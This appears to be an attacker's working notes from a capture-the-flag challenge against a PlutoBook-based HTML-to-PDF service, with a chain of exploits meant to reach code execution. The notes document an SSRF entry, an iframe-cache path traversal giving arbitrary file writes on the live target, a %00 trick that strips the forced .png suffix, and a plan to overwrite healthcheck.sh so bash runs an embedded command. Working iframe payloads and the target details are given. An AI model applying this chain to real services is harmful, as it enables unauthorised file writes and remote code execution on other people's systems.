# Document Flow Optimizer — PlutoBook html2pdf pwn
Target: https://a3cc62b600a5484cb230.kit.sasc.tf  (SSRF: fetches attacker http URL, renders to PDF)
Goal: RCE as uid app -> run setuid /readflag please -> read /flag.txt (root 0400).
Binary: tools/html2pdf = PlutoBook 0.19.0 (custom build). asserts ON, exceptions ON.
No JS engine, no system/exec. file:// unsupported (only http/https). Reachable: HTML/CSS/SVG/image parsers.
OOB HTTP: cloudflared tunnel (host) OR local docker rig (unlimited attempts).
Local rig: docker container 'dfdbg' (image docflow-html2pdf-web) w/ gdb+root; serves /w via http.server:9000.
  run: /app/tools/html2pdf http://127.0.0.1:9000/<f> out.pdf --cache /tmp/c ; exit>128 => signal (6=assert DoS, 11=SEGV).
Speed: ~50 runs/s/worker for normal pages.

## LIVE-TARGET CACHE PRIMITIVE (confirmed 2026-08-30, both instances old + new)
- Attacker server (local 8899, server.py) + cloudflared quick tunnel URL (get from tunnel.out).
- POST https://<inst>.kit.sasc.tf/convert  form `url=http(s)://<tunnel>/page.html`.
- html2pdf fetches page + iframes, renders, caches subframe PNGs to /app/work/.cache/<urlpath>.png.
- Cache filename built by FUN_001cb3e0: sanitizer whitelist (A-Za-z0-9-_.% , others->'-') THEN percent-decode
  %XX->byte; `..` segments dropped; `.png` ALWAYS appended (immutable, bytes 0x2e 70 6e 67).
- Cache WRITE (miss) + cache HIT READ (persist across conversions, ~1h age). Confirmed working.
- **CONFIRMED BLOCKER: remote fetch-stage drops iframe URLs whose decoded path escapes root**
  (leading/`excess ../`). Only the in-cache form `/a/b/c/%2e%2e/%2e%2e/%2e%2e/NAME` is fetched
  (writes cache/NAME.png). Cannot escape /app/work/.cache => cannot overwrite /app/tools/html2pdf
  or any /app/.py etc. Rendered-PNG content + forced .png + no exec-of-cache => in-cache is a
  DEAD END for RCE on live. (Local dfdbg binary DOES fetch leading-.. , so local!=remote deploy.)
- => RCE path is a memory-corruption bug in html2pdf parsers (HTML/CSS/SVG/img), NOT the cache.

## Audited (all DoS/leak, NOT clean RCE):
- HTML parser adoption-agency OOB insert (d7ca9db) = assert abort (SIGABRT). CONFIRMED DoS.
- foreign-content at(-1) (a51d250) = throw/abort. base64/dataURL bounded. error buffer bounded.
- image ARGB32 stride loop: cairo stride==width*4 => no OOB. stb v2.29 patched.
- custom url.cpp path-normalize: bounded. counters/pad: OOM DoS. qrcode(): bounded. lowerName[64]: bounded.
- SVG path/transform parseNumberList(values[6],off,cnt): callers all <=6, bounded.

## Current: fuzzing exact binary (splice fuzzer /sfuzz.py, corpus /cor, 12 workers) + img fuzzer /imgfuzz.py.
Looking for SIGSEGV (excl assert 6). Crashes -> /crash.

## *** BUG FOUND: arbitrary file write via iframe cache path traversal ***
The challenge author ADDED `--cache` + `--no-iframes` (NOT in upstream plutobook 0.19.0).
Iframes are pre-rendered to PNG and cached at: <cachedir>/<url-path>.png  (dirs auto-created).
URL path is used almost verbatim; %2e%2e is decoded AFTER normalization => traversal works.
PoC: <iframe src="http://HOST/%2e%2e/%2e%2e/tmp/PWNED.html"> => writes /tmp/PWNED.html.png
Constraints: attacker controls dir+basename; ".png" ALWAYS appended; content = rendered PNG (semi-controlled bytes).
App runs as uid 10001 app, cwd/job_dir=/app/work/job-*, CACHE_DIR=/app/work/.cache, HOME=job_dir, PATH=/usr/bin:/bin.
Goal: turn write -> exec as app -> /readflag please.

## CONFIRMED ON LIVE TARGET (instance c84fa777c1734cd5bfe6)
Arbitrary file write as uid app, ANY path (traversal clamps at /), forced ".png" suffix.
Payload: <iframe src="https://OOB/%2e%2e/%2e%2e/app/static/PWNMARK">
 -> wrote /app/app/static/PWNMARK.png ; verified GET /static/PWNMARK.png = 200 PNG.
Notes:
 - iframe must get an HTTP RESPONSE (404/400 fine; connect-failure = no write). CF 400 works.
 - libcurl sends %2e%2e RAW; cache path built from raw URL path, percent-decoded AFTER normalization.
 - write FOLLOWS SYMLINKS (fopen "w"). Content = cairo PNG (magic fixed), but PIXELS are attacker-controlled
   (CSS bg color #414243 -> raw bytes 41 42 43 in zlib-decompressed IDAT).
 - fontconfig scans $HOME/.fonts and indexes by CONTENT not extension; HOME(app)=/app  => /app/.fonts/x.png IS parsed as a font.
NEXT: write->exec. Candidates: (a) /app/.fonts/*.png malicious font -> FreeType/harfbuzz exploit;
 (b) overwrite something re-read by gunicorn; (c) symlink abuse.

## *** SUFFIX BYPASS: %00 in iframe URL path ***
libcurl sends raw NUL; plutobook stores it in the std::string path, appends ".png" AFTER the NUL,
then passes path.c_str() to cairo -> truncated at NUL => file written with EXACT attacker name, no .png.
Requires an OOB server that tolerates a NUL in the request line (python http.server crashes) -> use raw socket server.
PoC: <iframe src="http://SRV/NOSUFFIX%00X"> => creates <cache>/NOSUFFIX
=> ARBITRARY PATH + ARBITRARY FILENAME + (content = cairo PNG bytes).
Next: content is a PNG. Need a target tolerant of leading PNG bytes -> python (no), bash (no)...
BUT: PNG pixel bytes are attacker-controlled via CSS colors.

## *** FULL CHAIN (validated locally) ***
1. iframe cache path traversal -> arbitrary dir/file write as app.
2. %00 in iframe URL path -> ".png" appended AFTER NUL -> c_str() truncates -> EXACT filename (no .png).
3. Target /app/healthcheck.sh (app-owned, executed by docker HEALTHCHECK every 30s with bash).
4. Content is a cairo PNG, but bash runs a script LINE BY LINE: garbage lines = "command not found",
   and an embedded "\n<cmd>\n" line EXECUTES (verified: /readflag please > /tmp/PWNED_FLAG worked).
   -> need our bytes verbatim in the PNG => deflate STORED blocks (level 0) OR incompressible data.
REMAINING: force cairo/libpng to emit our exact bytes.

## STATUS (honest)
VERIFIED ON LIVE TARGET:
 - SSRF render of attacker URL -> PDF returned.
 - Arbitrary file write as `app` via iframe-cache path traversal.
   Proof: wrote /app/app/static/PWNMARK.png ; GET /static/PWNMARK.png -> 200 image/png.
VERIFIED LOCALLY (exact challenge image, container `dfdbg`):
 - %00 suffix bypass -> exact filename, no .png  (file "/tmp/nc/NOSUFFIX").
 - Overwrite of existing files works; write follows symlinks; traversal clamps at /.
 - bash executes a command embedded in a PNG (line-by-line) -> ran /readflag, got local test flag.
NOT YET DONE:
 - Making cairo's cache PNG contain chosen bytes.
   Blockers: libpng adaptive filtering (Sub/Up, not None), RGBA alpha byte every 4th byte,
   and the render not reproducing input pixels 1:1 (img not drawn / antialiasing).
 - Therefore the LIVE flag is NOT captured yet.
NEXT STEPS:
 - Get exact pixel control in the frame render (debug why <img> isn't drawn; try many 1x1 abs-positioned
   divs with rgba() to also control the alpha byte), then solve pixels for the per-row filter actually
   chosen (iterate: render -> read filter -> solve -> re-render) so the payload lands verbatim in a
   stored deflate block; write it over /app/healthcheck.sh (runs every 30s as app via docker HEALTHCHECK)
   with payload: /readflag please > /app/app/static/f.txt , then GET /static/f.txt.
 - Live delivery needs an OOB server that tolerates a raw NUL in the request line (raw socket, /rawsrv.py);
   Cloudflare rejects %2e%2e (400) but the write still happens, so a CF tunnel is fine for traversal.
